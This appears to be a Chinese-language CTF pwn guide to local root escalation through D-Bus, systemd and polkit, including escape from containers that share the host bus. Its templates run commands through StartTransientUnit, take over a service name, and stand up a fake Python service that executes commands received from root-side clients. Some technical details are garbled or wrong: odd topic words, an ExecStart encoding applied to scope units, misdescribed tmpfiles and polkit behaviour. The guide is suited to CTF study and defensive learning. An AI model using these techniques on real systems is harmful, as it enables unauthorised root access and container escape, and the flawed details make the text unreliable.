---
title: "CTF Pwn - D-Bus 与 systemd：从总线策略到本地提权"
categories: ["pwn"]
topics:
  - "D-Bus 消息与总线策略"
  - "systemd 的 unit 与 Polyfill"
  - "polkit/NAME 与特权的边界"
  - "容器内可达的总线"
signals:
  - "环境里有 `systemctl`、`busctl`、`dbus-send` 且被授予某种服务"
  - "`/etc/dbus-1/system.d/` 里有可写的策略文件"
  - "题面提到 systemd、unit、polkit 或 user bus"
  - "容器里挂了 `/run/dbus` 或宿主 `/var/run`"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - D-Bus 与 systemd：从总线策略到本地提权

> **适用版本**：dbus 1.12/1.14、systemd 245–255、polkit 0.116–124；`StartTransientUnit` 的属性编码与授权结果字段随版本漂移，结论需实测
> **最后更新**：2026-12-10
> **覆盖**：总线上的攻击面，怎么从"能调一个方法"变成"能执行命令"
> **参考**：freedesktop.org 的 D-Bus 规范与 systemd D-Bus API 文档、man7 的 dbus-daemon 手册、polkit 官网

**与既有文章的分工**：本文只走"总线 → unit → polkit"这条由内到外的提权路径，把每个接口的语义和最短链讲清楚；容器逃逸的通用手筋（capability、cgroup、挂载点操纵）见 `pwn-container-escape.md`，文件描述符与 fsop 层面的细节见 `pwn-io-file-fsop.md`，本文不重复。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：总线工具与环境同时出现**。目标里能执行 `busctl`、`gdbus`、`dbus-send`、`systemctl` 中的任意两个，并且 `ls /run/dbus/system_bus_socket` 或 `echo $DBUS_SESSION_BUS_ADDRESS` 有输出，就说明题目把总线当成一条真实通道，而不只是 systemd 的附属品。

**信号二：策略目录可写**。`/etc/dbus-1/system.d/`、`/usr/share/dbus-1/system.conf`、`/usr/share/dbus-1/session.conf` 三者中任一可被当前用户写，或者 `*.conf` 的属主是非 root，等价于攻击者可以直接改写"谁能 own 哪个名字、谁能给谁发消息"，这条通常一步到位。

**信号三：题面点名 unit、polkit 或 user bus**。描述里出现 `systemd-run`、`transient unit`、`polkit`、`pkexec`、`--user` 这类词，基本可以把方向锁定在"服务管理器替我执行命令"，而不是传统的 SUID 枚举。

**信号四：容器里挂着宿主总线**。`/run/dbus/system_bus_socket` 或整个宿主 `/var/run` 被 bind mount 进容器，且 `/proc/1/comm` 是 `systemd`，此时容器里的一条 `busctl call` 能直接改宿主的 unit，逃逸面与提权面重合。

**信号五：名字与接口有空白**。`busctl list` 里出现自研服务名、`busctl introspect` 能看到 `Exec`/`Start`/`Run` 之类的方法、或某条 policy 用了通配的 `send_destination`，这些都是"能调一个方法"的上游线索。

Triage 决策（按序命中即停）：

1. 能写 `/etc/dbus-1/system.d/*.conf` 或 `system.conf` → 直接给自己 own 名字并放行调用，走链 A。
2. 能调 `org.freedesktop.systemd1.Manager` 且未被 polkit 拦 → 直接 `StartTransientUnit`，走链 B。
3. 只能 own 一个名字、或有 root 侧客户端会连过来 → 伪造服务端，等对方把命令送进来。
4. 只拿到 user bus → 先看 `~/.config/systemd/user/` 与 lingering，再横向到 system bus。
5. 总线不可达 → 回到容器挂载与 `DBUS_SYSTEM_BUS_ADDRESS`，确认 socket 是否真的存在。

## 核心知识点

### 1. D-Bus 的两条总线与消息头

D-Bus 是消息总线：进程连到 `system` 或 `session`（user）两条总线之一，通过"名字"寻址。总线自身由 `org.freedesktop.DBus` 这个保留名提供服务，最常用的两个方法是 `ListNames`（当前已连接的名字）与 `RequestName`（申请 own 一个名字）。一条消息的头字段决定路由：`destination` 是目标名，`path` 是对象路径，`interface` 是接口，`member` 是方法名，`signature` 描述参数类型；五者合起来才唯一确定一次调用，缺一个就会落到 `UnknownMethod` 或 `UnknownObject`。名字分唯一名（`:1.42`）与 well-known 名（`com.example.Helper`），后者可以被 replace，这正是抢名字的基础。

在 `busctl` 里 `--system` 与 `--user` 是两套完全独立的连接，名字表互不可见；排查时把它们当成两台机器分别枚举，不要因为 system 侧没收获就断定总线不可用。

```bash
# 列出当前 user/system 总线上的连接名与服务名
busctl --user list
busctl --system list | head
# 调一个方法：gdbus call 依次给 destination / path / interface.member / 参数
gdbus call --system --dest org.freedesktop.DBus \
  --object-path /org/freedesktop/DBus \
  --method org.freedesktop.DBus.RequestName "com.x.Probe" 0
```

失败分支：`Failed to connect to bus` 说明 socket 不存在或 `DBUS_SYSTEM_BUS_ADDRESS` 指错，先确认 `/run/dbus/system_bus_socket`，再谈权限。

### 2. 策略文件与 own 的等价性

授权写在 `<policy>` 里：`allow`/`deny` 是动作，`send_destination`/`receive_sender` 限定收发的对端，`own` 限定能抢哪些名字，作用对象用 `user`、`group` 或 `context="default"` 匹配。默认策略在 `/usr/share/dbus-1/system.conf` 与 `session.conf`，站点级覆盖放 `/etc/dbus-1/system.d/*.conf`，后者按文件名排序叠加，同一 subject 上后出现的 `<deny>` 未必能推翻前面的 `<allow>`，安全做法是显式写 deny。关键结论：**能 own 一个名字就等于能冒充这个服务**，因为客户端只认名字不认 PID，root 侧客户端连上来之后，它调用的每一个方法都由攻击者的进程实现。

`<policy>` 的匹配是 subject 优先于 `context`，且 `deny` 在事件注册阶段就会求值：写错一行往往表现为整个服务起不来，而不是某次调用失败，所以看到"服务在但调不通"时先怀疑策略而不是代码。

```xml
<policy user="ctf">
  <allow own="com.example.Helper"/>
  <allow send_destination="com.example.Helper"/>
  <allow receive_sender="com.example.Helper"/>
</policy>
<policy context="default">
  <deny send_destination="com.example.Helper"/>
</policy>
```

失败分支：`RequestName` 返回 `AccessDenied` 说明 own 被拒，转去找"允许被谁调用"的服务，从 `receive_sender` 放行的一侧切入。

### 3. systemd Manager：从 start 到执行

`systemctl start foo.service` 在背后就是向 `org.freedesktop.systemd1` 的 `/org/freedesktop/systemd1` 发一次 `StartUnit("foo.service", "replace")`；`systemctl` 只是语法糖。真正危险的是 `StartTransientUnit`：它接受一个 `a(sv)` 属性数组，其中 `ExecStart` 可以直接内联命令行，不需要落任何 unit 文件，unit 名只做 `[a-zA-Z0-9:_.\-@]+` 加已知后缀的宽松校验。也就是说，只要能调这个方法，就能以 Manager 的身份（通常是 root）执行任意命令，且不进磁盘、不触发文件完整性检查。

`Manager` 还暴露 `GetUnit`、`LoadUnit`、`SetUnitProperties` 等方法，`GetUnit` 返回的其实是对象路径，拿它继续 `introspect` 比盲猜 `/org/freedesktop/systemd1/unit/...` 可靠得多。

```bash
# StartUnit：systemctl start 的等价调用，unit 必须已存在
busctl call --system org.freedesktop.systemd1 /org/freedesktop/systemd1 \
  org.freedesktop.systemd1.Manager StartUnit ss "foo.service" "replace"
# StartTransientUnit：ExecStart 内联，无需 unit 文件（属性编码需实测）
busctl call --system org.freedesktop.systemd1 /org/freedesktop/systemd1 \
  org.freedesktop.systemd1.Manager StartTransientUnit \
  ssa(sv) "pwn.scope" "replace" 1 ExecStart as 1 "/bin/sh -c 'id>/tmp/o'"
```

失败分支：返回 `Interactive authentication required` 或 `AccessDenied`，是 polkit 拦在方法前，转知识点 5 或改写 unit 文件走 `daemon-reload`。

### 4. unit、socket 与 tmpfiles

`.service` 的执行面由 `ExecStart`、`User`、`Group`、`CapabilityBoundingSet`、`ProtectSystem` 共同决定；`User=root` 加空 `CapabilityBoundingSet` 仍是 root，别被"限制"二字骗到。`.socket` 用 `SocketMode` 决定 socket 文件权限、`Accept=yes` 决定是否每个连接 fork 一个实例，配合 `ExecStart=` 可以做到"连上就执行"。`tmpfiles.d` 的 `f` 创建文件、`F` 创建并清空目录，若 `f` 的路径落在可写目录且内容可控，等于任意文件写。`systemd-run --user --scope` 与 `--property=` 本质相同：前者在当前 cgroup 起一个临时 scope，后者逐条拼 unit 属性，`--property=ExecStart=` 就是直接注入。

unit 的执行面不止 `ExecStart`：`ExecStartPre`、`ExecStopPost`、`ExecReload` 同样是执行点，且经常被审计脚本漏掉；只盯 `ExecStart` 会丢掉一半可利用的位置。

```bash
# --property 就是拼 unit 属性，--scope 表示不新建 service 而在当前 cgroup 执行
systemd-run --user --scope --property=ProtectSystem=no -- /bin/sh -c 'id'
# 若 /etc/systemd/system 可写：link 一个 unit 再 reload，让 systemd 重新扫描
systemctl --user link /tmp/pwn.service && systemctl --user daemon-reload
```

失败分支：`Unit ... is masked` 或 `Failed to load` 多为 unit 名或路径不合法，注意名字不能含 `/`、必须以 `.service`/`.scope` 等已知后缀结尾。

### 5. polkit：授权判定的捷径

polkit 把"谁能做什么"抽象成 action：`.policy` 文件里每个 `<action id="...">` 有 `allow_active`/`allow_inactive`/`allow_any` 三档，分别对应本地活跃会话、非活跃会话、其他。`pkexec` 与 `pkttyagent` 是它的两个前端：前者按 action 提权执行，后者在无会话时弹认证。`SetPassword` 与 `CheckAuthorization` 是总线上暴露的两个方法，前者改认证代理的密码、后者直接问"这个 subject 能不能做这个 action"。结论同样直接：**能注册 polkit action、或能改 `/usr/share/polkit-1/actions/` 下的 policy，就常常等于 root**，因为 `org.freedesktop.policykit.exec.path` 指向哪个二进制由 policy 决定。

`pkexec` 会清洗环境变量，别指望用 `LD_PRELOAD` 影响提权后的进程；真正可控的点是 `exec.path` 指向的二进制本身，以及 `.policy` 里对 `allow_active` 的那一行判断。

```xml
<action id="com.example.helper.run">
  <defaults>
    <allow_any>no</allow_any>
    <allow_inactive>no</allow_inactive>
    <allow_active>yes</allow_active>
  </defaults>
  <annotate key="org.freedesktop.policykit.exec.path">/usr/bin/helper</annotate>
</action>
```

失败分支：`pkexec` 报 `Not authorized` 而 `pkaction` 能列出 action，多半是 subject 与会话不匹配，改用 `pkttyagent` 拿活跃会话再试。

### 6. 提权链与容器里的总线

最短的两条链：链 A 是 `RequestName` 抢名字，让 root 侧客户端连到攻击者的伪服务，等它把带命令的请求送进来；链 B 是直接 `StartTransientUnit`，一步执行。二者都依赖"总线可达 + 方法未被 polkit 挡"。容器场景再补一刀：`--privileged` 或 bind mount 宿主 `/run/dbus` 时，容器内进程与宿主进程共享同一条 system bus，`busctl call` 的对象就是宿主 systemd，容器边界在这条路径上等于不存在；验证点必须放在宿主侧（例如宿主 `/tmp` 出现文件、`systemctl status` 看到新 unit），容器内看不到效果不代表没打进去。

两条链的验证点不同：链 A 要看 root 侧客户端是否真的发来了请求（回包、日志、`busctl monitor` 抓包），链 B 要看 unit 是否进入 `active` 以及命令副作用是否落地，别把"命令跑了但没输出"当成失败。

```bash
# 链 A：抢名字（flag 4 = replace existing），等 root 侧客户端连上来
gdbus call --system --dest org.freedesktop.DBus --object-path /org/freedesktop/DBus \
  --method org.freedesktop.DBus.RequestName com.example.Helper 4
# 链 B：借 systemd 执行，不落地文件
busctl call --system org.freedesktop.systemd1 /org/freedesktop/systemd1 \
  org.freedesktop.systemd1.Manager StartTransientUnit \
  ssa(sv) "pw.scope" "replace" 1 ExecStart as 1 "/bin/sh -c 'id>/tmp/o'"
```

失败分支：名字已被 own 时返回 `InQueue` 或 `Exists`，补 `ReleaseName` 再用 flag 4；执行无回显时把结果写文件再读，别只依赖 stdout。

## 攻击链与解题流程

### Step 1：确认总线与身份

**目的**：先回答"我在哪条总线上、以什么身份、对面是谁"，避免把 session bus 当成 system bus 白忙一场。
**命令**：`id; echo $DBUS_SESSION_BUS_ADDRESS; ls -l /run/dbus/system_bus_socket; busctl --system list --no-legend | head`
**失败分支**：socket 不存在或 `AccessDenied` 时不要急着放弃，检查是否有宿主 `/var/run` 挂载、`DBUS_SYSTEM_BUS_ADDRESS` 是否被改。

### Step 2：枚举服务、接口与方法

**目的**：把"能做什么"变成一张表：哪些名字可 own、哪些接口有 `Exec`/`Start`/`Run` 类方法、哪些 subject 被放行。
**命令**：`busctl --system list; busctl --system introspect org.freedesktop.systemd1 /org/freedesktop/systemd1; busctl --system tree org.freedesktop.systemd1`
**失败分支**：`introspect` 返回空多为该对象不实现 `Introspectable`，改用 `tree` 或直接按已知接口名盲调。

### Step 3：找写入点或 own 点

**目的**：确认攻击面是"改策略"、"改 unit"还是"抢名字"，三者对应三条完全不同的链。
**命令**：`ls -l /etc/dbus-1/system.d/; systemctl --user show-environment; find / -name '*.service' -writable 2>/dev/null`
**失败分支**：全都只读时，回到 Step 2 找"允许被调用的服务"，走伪造服务端 / 参数注入那条路。

### Step 4：把方法调用升级为命令执行

**目的**：用 `StartTransientUnit`、伪服务端或 polkit action 三条路之一，把"能调方法"落成"能跑命令"。
**命令**：`busctl call ... StartTransientUnit ssa(sv) "pw.scope" "replace" 1 ExecStart as 1 "/bin/sh -c 'id>/tmp/o'"`
**失败分支**：被 polkit 拦时先 `pkcheck --action-id ... --process $$` 看判定，再决定是改 policy 还是换 action。

### Step 5：验证与留证

**目的**：证明执行身份与影响面，尤其是容器场景要证明打到了宿主。
**命令**：`cat /tmp/o; systemctl status pw.scope; ls -l /proc/1/root/tmp/`
**失败分支**：容器内无输出不等于失败，去宿主侧同路径确认；unit 立即退出时用 `Type=oneshot` 或加 `sleep` 保活。

## 常见变体与绕过

- 策略只放行 `send_destination` 而未放行 `receive_sender`：消息能发出但回包被丢，改为单向触发（`ExecStart` 写文件）而不是等返回值。
- `StartTransientUnit` 被 polkit 按 `manage-units` 拦截：改走 `systemctl --user` + lingering，或用可写的 `.service` 加 `daemon-reload` 绕过方法级鉴权。
- 总线只暴露在抽象 namespace 里：用 `DBUS_SYSTEM_BUS_ADDRESS=unix:path=/proc/1/root/run/dbus/system_bus_socket` 指到宿主 socket。
- 名字抢不到：换 `RequestName` 的 flag（4 = replace），或先 `ListQueuedOwners` 找到持有者再 `ReleaseName`。
- polkit 版本差异导致 `allow_active` 不生效：用 `pkcheck --detail` 看实际判定，必要时伪造 `XDG_SESSION_ID` 冒充活跃会话。
- 容器内没有 `systemctl`：`busctl`/`gdbus` 能直连就不需要 CLI，方法签名照 D-Bus API 文档拼即可。

## 工具与脚本模板

下面三段分别覆盖枚举、伪造服务端、注入与验证；缩进块可整段复制，参数含义见行内注释，`--system` 与 `--user` 按目标替换。

枚举模板，先把总线上的名字和可写点一次列干净：

    # 1) 服务清单（跳过唯一名）
    busctl --system list --no-legend | awk '$1 !~ /^:/ {print $1, $2, $3}'
    # 2) 逐个 introspect，抓方法名里带 Exec/Start/Run 的接口
    for n in $(busctl --system list --no-legend | awk '$1 !~ /^:/ {print $1}'); do
      busctl --system introspect "$n" / 2>/dev/null | grep -E 'Exec|Start|Run' && echo "== $n"
    done
    # 3) 策略与 unit 的可写面
    ls -l /etc/dbus-1/system.d/ /usr/share/dbus-1/ 2>/dev/null
    # 4) polkit action 与 user 实例的 linger 状态
    pkaction --verbose 2>/dev/null | grep -i 'action id'
    loginctl show-user "$USER" 2>/dev/null | grep -i linger

伪造服务端模板，own 名字后等 root 侧客户端调用（依赖 python3-dbus 与 PyGObject，需实测）：

    import dbus, dbus.service, os
    from dbus.mainloop.glib import DBusGMainLoop
    DBusGMainLoop(set_as_default=True)
    bus = dbus.SystemBus()
    name = dbus.service.BusName("com.example.Helper", bus, replace_existing=True)
    class Helper(dbus.service.Object):
        @dbus.service.method("com.example.Helper", in_signature="s", out_signature="s")
        def Run(self, cmd):
            os.system(cmd)
            return "ok"
    Helper(bus, "/com/example/Helper")
    from gi.repository import GLib
    GLib.MainLoop().run()

执行与验证模板，一条命令完成"注入 + 读回"：

    busctl call --system org.freedesktop.systemd1 /org/freedesktop/systemd1 \
      org.freedesktop.systemd1.Manager StartTransientUnit \
      ssa(sv) "pwn.scope" "replace" 1 ExecStart as 1 "/bin/sh -c 'id>/tmp/pwn.out'"
    sleep 1
    cat /tmp/pwn.out; systemctl status pwn.scope --no-pager
    # 容器场景：副作用要回到宿主侧确认，路径按实际挂载点替换
    ls -l /proc/1/root/tmp/pwn.out 2>/dev/null

`ssa(sv)` 是 `StartTransientUnit` 的固定签名（unit 名、模式、属性数组），属性数组每个元素是"属性名 + 类型 + 值"，`as` 表示字符串数组；类型写错会直接报 `InvalidArgs`，而不是静默忽略。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
|---|---|---|
| 把 session bus 当 system bus | `busctl list` 里看不到目标服务 | 显式加 `--system`，或用 `DBUS_SYSTEM_BUS_ADDRESS` 指定 socket |
| 只看 `ListNames` 就下结论 | 名字在列表里但一个方法都调不通 | 用 `busctl introspect` 看接口，`ListActivatableNames` 看未启动的服务 |
| 忽略 `RequestName` 的 flag | 抢名字返回 `InQueue` 却以为失败 | 传 flag 4（replace existing），必要时先 `ReleaseName` |
| 以为只能靠 `systemctl start` | 没有 unit 写权限就直接放弃 | 直接调 `StartTransientUnit`，`ExecStart` 内联，不落地文件 |
| 读错 polkit 返回码 | `pkcheck` 返回 126/127 当成成功 | 只有 0 是有权限，126 未授权，127 是 action 未注册 |
| 只在容器内看效果 | 改了宿主 unit 却"没反应" | 验证点放宿主侧（宿主 `/tmp`、`systemctl status`），容器与宿主共享总线 |

## 进阶方向

- 研究 `org.freedesktop.systemd1` 的 `SetUnitProperties` 与 `AttachProcesses`：前者可在运行时强改已存在 unit 的属性，后者把进程塞进目标 cgroup。
- 关注 D-Bus 的 `Activation` 机制：`Exec`/`SystemdService` 字段让"名字被调用"变成"启动一个服务"，是另一条从名字到执行的路径。
- 分析 `dbus-broker` 与参考实现 `dbus-daemon` 在策略求值顺序上的差异，很多"该 deny 却没 deny"来自实现分歧。
- 看 `systemd --user` 的 lingering 与 `XDG_RUNTIME_DIR`：user 实例若被允许 lingering，用户态 unit 就能在登出后继续跑，并可能触达 system 级资源。
- 把总线当成 fuzz 目标：`Introspect` 返回的 XML 里常有未文档化的方法签名，非预期类型往往能触发参数校验漏洞。

## 参考来源

1. D-Bus Specification — https://dbus.freedesktop.org/doc/dbus-specification.html — 访问于 2026-12-10
2. dbus-daemon(1) manual page — https://man7.org/linux/man-pages/man1/dbus-daemon.1.html — 访问于 2026-12-10
3. systemd 官方站点 — https://systemd.io/ — 访问于 2026-12-10
4. org.freedesktop.systemd1 D-Bus API 文档 — https://www.freedesktop.org/software/systemd/man/org.freedesktop.systemd1.html — 访问于 2026-12-10
5. polkit 项目主页 — https://www.freedesktop.org/wiki/Software/polkit/ — 访问于 2026-12-10
6. busctl(1) manual page — https://www.freedesktop.org/software/systemd/man/busctl.html — 访问于 2026-12-10